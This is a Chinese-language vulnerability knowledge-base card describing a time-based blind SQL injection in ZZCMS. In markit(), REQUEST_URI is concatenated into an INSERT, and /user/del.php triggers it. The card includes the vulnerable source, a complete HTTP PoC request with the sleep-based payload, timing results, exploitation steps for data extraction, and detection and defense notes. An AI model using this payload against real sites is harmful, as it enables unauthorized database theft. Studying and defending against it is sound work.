---
id: web-generic-sqli-zzcms-markit-request-uri-insert-time-blind
title: ZZCMS 用户中心 markit 把 REQUEST_URI 拼进 INSERT：/user/del.php 触发非法操作记录写入，查询串闭合单引号后 /**/and/**/if(...,sleep(10),1))# 做时间盲注
type: scenario
domain: web
path: web/generic/sqli
technique: zzcms-markit-request-uri-insert-sqli
tags:
- php
- sqli
- time-blind
- zzcms
- request-uri
- cms
- insert-injection
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1320
  verified_at: '2026-12-16T13:32:00+08:00'
  notes: 已对照原文全文与3张截图核对：markit() 源码、stopsqlin.php 2-5行黑名单、/user/del.php 的 editor<>userName 触发 markit 与原文一致；Burp 请求行 payload POST /user/del.php?ssss','1'/**/and/**/if(0<(select/**/count(*)/**/from/**/zzcms_admin),sleep(10),1))#、假条件 0= 变体、POST body id[]=4&submit=删除&pagename=advzt_manage.php&page=1&tablename=zzcms_ztad、Content-Length 94 与截图一致；响应 200、853 字节、真 12,058 ms / 假 2,059 ms 与截图一致。已修正卡片调用表中 3 处文件名转录错误（admin.php→advzt.php、dis_show.php→dls_show.php、ztlyuan_show.php→ztliuyan_show.php，并补 dl.php）。原文无 SQLi CVE 编号、无受影响版本字段；未复测。
url: /docs/web/generic/sqli/web-generic-sqli-zzcms-markit-request-uri-insert-time-blind/
draft: false
kb_aliases:
- zzcms markit 注入
- REQUEST_URI 拼入 SQL
- zzcms_bad 注入
- del.php 时间盲注
- 用户中心时间盲注
- REQUEST_URI insert 注入
---

## 一句话结论

ZZCMS 的 `markit()`（`/inc/function.php`）把 `"http://".$_SERVER['HTTP_HOST'].$_SERVER['REQUEST_URI']` 直接拼进 `insert into zzcms_bad (username,ip,dose,sendtime) values('...', '$userip', '$url', '...')`；用户中心多个页面（原文以 `/user/del.php` 为例）在记录 `editor` 与 Cookie `UserName` 不同时会调用它。`/inc/stopsqlin.php` 只对 REQUEST_URI 做 XSS 关键字黑名单。攻击者在保持路径为 `/user/del.php` 的前提下把 SQL 放进 `?` 后的查询串，闭合 `dose` 字段的单引号并构造 `','1'/**/and/**/if(<条件>,sleep(10),1))#`，即可把 INSERT 的第 4 个值变成布尔表达式做时间盲注（条件真响应 ~12s，假 ~2s）。

## 原理

- **漏洞函数**（`/inc/function.php`）：
  ```php
  function markit(){
      $userip=$_SERVER["REMOTE_ADDR"];
      $url="http://".$_SERVER['HTTP_HOST'].$_SERVER['REQUEST_URI'];
      echo $url;
      query("insert into zzcms_bad (username,ip,dose,sendtime)values('".$_COOKIE["UserName"]."','$userip','$url','".date('Y-m-d H:i:s')."')") ;
  }
  ```
  `$url` 由 Host 头 + REQUEST_URI（路径 + 原始查询串）拼成，攻击者完全可控，且以单引号字符串形式直接拼进 INSERT 的 `dose` 列，无转义。
- **过滤现状**：`/inc/stopsqlin.php` 第 2-5 行只检查 `strpos($_SERVER['REQUEST_URI'],'script')`、`'%26%2399%26%'`、`'%2F%3Cobject'` 并 `die("无效参数")`——这是面向 XSS 的黑名单，对 SQL 注入所需单引号/逗号/注释毫无限制。
- **触发点**：`markit()` 在 user 中心多处被调用（原文列出的调用表：/user/advzt.php、ask.php、baojia.php、del.php、dl.php、dls_show.php、domain.php、job.php、licence.php、pp.php、special.php、wangkan.php、zh.php、zs.php、zs_elite.php、ztliuyan_show.php、zx.php 等，多数随后 `showmsg('非法操作！警告：你的操作已被记录！小心封你的用户及IP！')`）。以 `/user/del.php` 为例：按 POST 的 `id[]`、`tablename` 查记录，若 `$row["editor"] <> $username`（`$username` 取 Cookie `UserName`）就调用 `markit()`——改 Cookie 里 `UserName` 的值使查询出的 editor 与之不同即可触发。
- **注入点的位置**：注入点位于 URL（REQUEST_URI）。SQL 不能直接放路径段（路径必须是可执行的 `/user/del.php` 才能进入该 PHP 跑 markit），所以把 SQL 放进 `?` 后的查询串——查询串会原样并入 REQUEST_URI 的 `$url`。
- **payload 与 SQL 变形**（原文 Burp 实测）：
  - 查询串：`?ssss','1'/**/and/**/if(0<(select/**/count(*)/**/from/**/zzcms_admin),sleep(10),1))#`
  - 拼出的 SQL：`insert into zzcms_bad (username,ip,dose,sendtime)values('est','10.250.11.13','http://10.250.11.13/user/del.php?ssss','1' and if(0<(select count(*) from zzcms_admin),sleep(10),1))#','2019-05-16 ...')`
  - 拆解：`'http://...?ssss'` 结束 dose 字段；`'1'` 作为第 4 个值开头；`/**/and/**/if(<cond>,sleep(10),1)` 让第 4 个值成为布尔表达式；`))` 依次闭合 `if(` 与 `values(`；`#` 注释掉余下的 `','<时间>')`，语句语法合法。
  - 用 `/**/` 代替空格（HTTP 请求行不能带空格，也避免 URL 编码改变 REQUEST_URI 字节）。
- **时间盲注观测**：`if(cond,sleep(10),1)` 在 cond 为真时 `sleep(10)`。原文两组请求：`if(0<(select count(*) from zzcms_admin),...)`（存在管理员，真）响应 **12,058 ms**；`if(0=(...),...)`（假）响应 **2,059 ms**，约差 10 秒，构成稳定 oracle。

## 触发条件

- 目标为 ZZCMS（`zzcms_*` 表前缀，原文称某 CMS 2019）且可使用其用户中心功能。
- 攻击者有可登录的前台账号会话（Cookie `UserName`/`PassWord`）。
- 存在能触发 `markit()` 的请求：如 `/user/del.php` POST `id[]`、`tablename` 指向 `editor` 不等于当前 Cookie `UserName` 的记录（原文用 `tablename=zzcms_ztad`、`pagename=advzt_manage.php`、`id[]=4`）。
- 查询串中的 payload 不含 stopsqlin 的三个 XSS 黑名单关键字。

## 利用步骤

1. 登录用户中心取得会话（Cookie `UserName` 等）。
2. 向 `/user/del.php` POST 正常字段（`id[]=4&submit=删除&pagename=advzt_manage.php&page=1&tablename=zzcms_ztad`）并让 `editor <> UserName`，确认响应出现「非法操作！警告：你的操作已被记录！」（已进入 markit）。
3. 在 URL 查询串加入 SQL：`POST /user/del.php?ssss','1'/**/and/**/if(0<(select/**/count(*)/**/from/**/zzcms_admin),sleep(10),1))# HTTP/1.1`（body 同上）。
4. 对比响应时间：真条件约 12s、假条件（`0=` 变体）约 2s → 得到时间盲注 oracle。
5. 按时间盲注常规替换条件逐字符取数据（子查询/ascii/substr 等），payload 结构不变。
6. 修复：对 `$_SERVER['REQUEST_URI']` 过滤（原文建议），并对 SQL 拼接做参数化/转义。

## PoC

```http
POST /user/del.php?ssss','1'/**/and/**/if(0<(select/**/count(*)/**/from/**/zzcms_admin),sleep(10),1))# HTTP/1.1
Host: 10.250.11.13
Cookie: UserName=est; PassWord=...
Content-Type: application/x-www-form-urlencoded
Content-Length: 94

id[]=4&submit=删除&pagename=advzt_manage.php&page=1&tablename=zzcms_ztad
```

条件为假的对照：

```http
POST /user/del.php?ssss','1'/**/and/**/if(0=(select/**/count(*)/**/from/**/zzcms_admin),sleep(10),1))# HTTP/1.1
```

原文实测响应：真条件 12,058 ms / 假条件 2,059 ms（HTTP 200，响应体 853 字节）。说明：PoC 按原文截图整理，目标与凭据已按原文匿名字段；本会话未复测。

## 变体与关联

- **同 sink 的另类漏洞**：[[web-generic-xss-zzcms-ask-markit-bad-record-host-uri-stored]] —— 同一 `markit()` 落库（`zzcms_bad`）与 `echo $url`，在管理员查看非法操作记录时触发存储型 XSS（原文提到"已有师傅提交了有关的 XSS 的 CVE，利用的地方是一样的"）；本卡是其 SQL 注入方向，缺陷类不同。
- **ZZCMS 其它注入卡**：[[web-generic-sqli-zzcms-top-http-host-userdomain-union]]（Host 头拼 userdomain）、[[web-generic-sqli-zzcms-ask-cookie-union-option]]（askbigclassid Cookie UNION）、[[web-generic-sqli-zzcms-ajax-zs-cookie-pxzs-orderby]]（pxzs ORDER BY 盲注）、[[web-generic-sqli-zzcms-logincheck-getip-xff-update-injection]]（getip/XFF UPDATE）、[[web-generic-sqli-zzcms-adv2-update-bitwise-or-time-blind]]、[[web-generic-sqli-zzcms-showcookiezs-cookie-cpid-in-union]]。
- **变体**：同一 INSERT 的 `username` 值来自 `$_COOKIE["UserName"]` 也未转义（原文未利用，是否可绕过会话校验需另测）；`$url` 还被 `echo` 输出（见同 sink 的 XSS 卡）；其它调用 markit 的用户中心页面同样可用。

## 检测与防御

- **检测**：访问日志/请求行中查询串含 `'`、`/**/`、`sleep(`、`#` 等 SQL 片段；同一接口响应耗时相差约 10 秒；`zzcms_bad.dose` 表记录中出现含 SQL 关键字或异常长的 URL。
- **防御**：对 `$_SERVER['REQUEST_URI']` 做输入过滤（原文建议）并改用参数化 INSERT/转义；`stopsqlin.php` 不能只做 XSS 黑名单，需覆盖单引号、注释符等 SQL 元字符；用户中心 markit 的记录动作应有频率限制与告警；数据库账号最小权限。
